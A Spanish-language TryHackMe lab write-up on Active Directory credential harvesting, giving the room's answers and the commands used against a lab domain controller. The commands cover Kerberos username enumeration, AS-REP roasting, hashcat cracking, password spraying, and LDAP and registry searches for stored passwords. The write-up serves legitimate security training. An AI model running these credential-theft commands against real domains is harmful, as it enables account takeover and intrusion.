# Recolección de credenciales — TryHackMe (TA0006)

Sala de TryHackMe sobre **Credential Access (TA0006)**. IP: `10.67.186.59` — dominio `thm.red`, host `CREDS-HARVESTING-AD`.
Objetivo: (1) buscar la palabra clave `flag` en el registro de Windows con `reg query` y (2) enumerar Active Directory para obtener la contraseña del usuario **víctima** guardada en su campo *description*.

## ✅ Respuestas

| Pregunta | Respuesta |
|----------|-----------|
| **1. Valor de la palabra clave `flag` en el registro** | `password: 7tyh4ckm3` — clave `HKEY_LOCAL_MACHINE\SYSTEM\THM`, valor `flag` (REG_SZ) |
| **2. Contraseña del usuario víctima (campo description)** | `Passw0rd!@#` — usuario `victim`, description: `Change the password: Passw0rd!@#` |

---

## 1. Reconocimiento — puertos

```bash
nmap -Pn -sV --version-intensity 2 -T4 -p- 10.67.186.59
```

| Puerto | Servicio | Detalle |
|--------|----------|---------|
| 22/tcp | ssh | OpenSSH_for_Windows_7.7 (acepta password) |
| 53/tcp | domain | Simple DNS Plus |
| 80/tcp | http | Microsoft IIS httpd 10.0 (página por defecto, ASP.NET) |
| 88/tcp | kerberos-sec | Microsoft Windows Kerberos |
| 135/tcp | msrpc | Microsoft Windows RPC |
| 139/tcp | netbios-ssn | — |
| 389/tcp | ldap | AD LDAP (Domain: thm.red) |
| 445/tcp | microsoft-ds | SMB (signing:True) |
| 464/tcp | kpasswd5 | Cambio de contraseña Kerberos |
| 593/tcp | ncacn_http | RPC over HTTP |
| 636/tcp | ldaps | LDAP SSL |
| 3268/3269/tcp | ldap/ldaps | Global Catalog |
| 3389/tcp | ms-wbt-server | RDP (NLA desactivado) |
| 9389/tcp | adws | AD Web Services |

**No hay WinRM (5985/5986)** → la vía de shell es **SSH** o **RDP**.

---

## 2. Fingerprint del dominio

```bash
nxc smb 10.67.186.59
# [*] Windows 10 / Server 2019 Build 17763 x64
# (name:CREDS-HARVESTIN) (domain:thm.red) (signing:True) (SMBv1:None) (Null Auth:True)

nxc ldap 10.67.186.59
# (name:CREDS-HARVESTING-AD) (signing:None) (channel binding:No TLS cert)
```

---

## 3. Intentos de acceso sin credenciales (fallidos)

| Vector | Comando | Resultado |
|--------|---------|-----------|
| Bind LDAP anónimo | `ldapsearch -x -H ldap://10.67.186.59 -b "dc=thm,dc=red" "(objectClass=user)" description` | `Operations error ... a successful bind must be completed` (AD exige bind autenticado) |
| Bind LDAP anónimo GC | `ldapsearch -x -H ldap://10.67.186.59:3268 ...` | Mismo error |
| SMB sesión nula | `nxc smb 10.67.186.59 -u '' -p '' --shares` | `STATUS_ACCESS_DENIED` |
| Shares directos | `smbclient -N //10.67.186.59/{IPC$,C$,SYSVOL,NETLOGON}` | `NT_STATUS_ACCESS_DENIED` |
| RPC nulo | `rpcclient -U '' 10.67.186.59 -c 'querydispinfo; enumdomusers'` | `NT_STATUS_ACCESS_DENIED` |
| RID brute force | `nxc smb ... --rid-brute` | Sin resultados |
| Usuario guest | `nxc smb 10.67.186.59 -u guest -p ''` | `STATUS_ACCOUNT_DISABLED` |
| RDP anónimo | `nxc rdp 10.67.186.59 -u '' -p ''` | `STATUS_LOGON_FAILURE` |
| Zona DNS (AXFR) | `dig @10.67.186.59 thm.red AXFR` | `Transfer failed` |
| IIS | `curl http://10.67.186.59/` + `/robots.txt /login /admin /flag` | Página IIS por defecto, resto `404` |
| Credenciales genéricas | `nxc ssh ... administrator:Password/Password1/P@ssw0rd, admin:admin, user:user, thm:thm, victim:victim` | Todas `[-]` |

**Conclusión:** sin credenciales no hay acceso directo → hay que fabricarlas.

---

## 4. Enumeración de usuarios por Kerberos

Sin bind LDAP, el KDC (puerto 88) sigue sirviendo de oráculo de usuarios:

```bash
kerbrute userenum -d thm.red --dc 10.67.186.59 /tmp/opencode/usernames.txt
```

```
[+] VALID USERNAME:  thm@thm.red
[+] VALID USERNAME:  victim@thm.red
[+] VALID USERNAME:  admin@thm.red
[+] VALID USERNAME:  administrator@thm.red
Done! Tested 157 usernames (4 valid)
```

---

## 5. AS-REP Roast → cracking de la contraseña de `victim`

El usuario `victim` tiene `UF_DONT_REQUIRE_PREAUTH` (no exige preautenticación) → se le puede pedir un AS-REP sin conocer la contraseña y crackearlo:

```bash
impacket-GetNPUsers thm.red/ -usersfile users4.txt -dc-ip 10.67.186.59 -no-pass
```

```
$krb5asrep$23$victim@THM.RED:bfae3972aca43222bf2983d19adf1137$9a2fdb14...
[-] User admin doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User thm doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
```

Spray de contraseñas fallido (8 intentos por usuario, suficiente para no arriesgar bloqueo):

```bash
kerbrute passwordspray -d thm.red --dc 10.67.186.59 users4.txt "Password1"   # 0 successes
```

Cracking con hashcat (`-m 18200` = AS-REP). rockyou y john.lst agotados → se usan las listas de SecLists:

```bash
cat /home/kali/SecLists/Passwords/Common-Credentials/*.txt \
    /home/kali/SecLists/Passwords/darkc0de.txt \
    /home/kali/SecLists/Passwords/corporate_passwords.txt ... | sort -u > big.txt   # 17.538.806 contraseñas

hashcat -m 18200 victim.asrep big.txt -O
```

```
$krb5asrep$23$victim@THM.RED:...:Passw0rd!@#
```

**Contraseña de `victim`: `Passw0rd!@#`** (velocidad 638 kH/s)

---

## 6. Tarea 2 — Enumeración AD: descripción de la víctima

Con credenciales reales, el bind LDAP funciona:

```bash
ldapsearch -x -H ldap://10.67.186.59 -D "victim@thm.red" -w 'Passw0rd!@#' \
  -b "dc=thm,dc=red" "(objectClass=user)" sAMAccountName displayName description
```

```
dn: CN=Administrator,CN=Users,DC=thm,DC=red
description: Built-in account for administering the computer/domain

dn: CN=THM Victim,OU=Domain Controllers,DC=thm,DC=red
description: Change the password: Passw0rd!@#      <-- RESPUESTA
sAMAccountName: victim

dn: CN=THM User,OU=Domain Controllers,DC=thm,DC=red
sAMAccountName: thm

dn: CN=Admin THM,OU=Domain Controllers,DC=thm,DC=red
sAMAccountName: admin

dn: CN=THM Admin BK,OU=Domain Controllers,DC=thm,DC=red
sAMAccountName: bk-admin
sAMAccountName: svc-thm / test-user / sshd / thm-local / krbtgt / Guest
```

**Usuarios del dominio:** `administrator`, `guest`, `krbtgt`, `thm`, `victim`, `admin`, `svc-thm`, `bk-admin`, `test-user`, `sshd`, `thm-local`.

---

## 7. Tarea 1 — `reg query` con la palabra clave "flag"

Sesión SSH con las credenciales obtenidas (no hay WinRM):

```bash
sshpass -p 'Passw0rd!@#' ssh victim@10.67.186.59 "reg query HKLM /f flag /t REG_SZ /s"
```

508 coincidencias (todo ruido de Windows: `Flags`, `RunFlags`, `IE5_UA_Backup_Flag`…), pero una clave propia del laboratorio:

```
HKEY_LOCAL_MACHINE\SYSTEM\THM
    flag    REG_SZ    password: 7tyh4ckm3
```

Confirmación directa de la clave:

```bash
sshpass -p 'Passw0rd!@#' ssh victim@10.67.186.59 "reg query HKLM\SYSTEM\THM"
# HKEY_LOCAL_MACHINE\SYSTEM\THM
#     flag    REG_SZ    password: 7tyh4ckm3
```

También se revisó `HKCU` (10 coincidencias, todas ruido de accesibilidad/IE, sin flag).

---

## 8. Cadena de ataque resumida

```
nmap (recon) → kerbrute userenum (4 usuarios)
      → impacket-GetNPUsers (AS-REP de victim, sin preauth)
      → hashcat -m 18200 + SecLists → Passw0rd!@#
      ├→ ldapsearch (bind) → descripción AD → respuesta pregunta 2
      └→ ssh victim@10.67.186.59 → reg query HKLM /f flag → respuesta pregunta 1
```

---

## 9. Lecciones aprendidas

- **LDAP anónimo no sirve en AD real**: aunque el bind nulo devuelva `[+]`, las búsquedas fallan con `000004DC` — hace falta un bind autenticado.
- **`Null Auth:True` en SMB no implica lectura**: solo acepta la sesión; después `STATUS_ACCESS_DENIED` en shares, RPC y RID brute.
- **Kerberos es el oráculo de usuarios de AD**: `kerbrute userenum` funciona sin ninguna credencial.
- **AS-REP Roast** (`impacket-GetNPUsers -no-pass`) convierte una mala configuración (sin preauth) en hash crackable — aquí fue la puerta de entrada.
- **Sin WinRM no hay evil-winrm**: la vía de shell es **SSH para Windows** (OpenSSH_for_Windows) o **RDP**.
- El registro de Windows es una fuente de credenciales infravalorizada (`reg query HKLM/HKCU /f password /s`), igual que las descripciones de AD: aquí ambas pistas estaban guardadas en texto claro.
- Crackear con **SecLists** cuando rockyou falla: `Passwords/Common-Credentials/*.txt` (17,5 M) encontró en segundos lo que rockyou no tenía.
